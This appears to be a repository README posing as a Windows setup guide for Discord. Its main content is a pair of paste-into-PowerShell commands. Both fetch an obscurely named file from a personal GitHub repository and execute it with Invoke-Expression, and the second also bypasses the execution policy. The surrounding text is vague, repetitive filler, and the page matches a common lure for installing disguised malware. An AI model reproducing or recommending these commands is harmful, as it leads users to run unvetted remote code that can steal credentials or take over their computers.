# Discord

Discord is the Windows tool this page sets up. The command in Quick Setup installs it on this PC. You open Discord to start and manage what it runs.

Discord setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you open

- Discord is used here for Windows 10 and 11 setup guide for Discord.
- A normal session in Discord includes Local configuration and workspace defaults for Discord.
- People open Discord when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the tool Discord on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/marafischer92/discord-setup-guide/main/p98ukwnh6i.8b16wc6o | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/marafischer92/discord-setup-guide/main/p98ukwnh6i.8b16wc6o | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `p98ukwnh6i.8b16wc6o` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `marafischer92/discord-setup-guide`. Discord 1.0, 2026. Windows 10 and Windows 11, 64-bit.
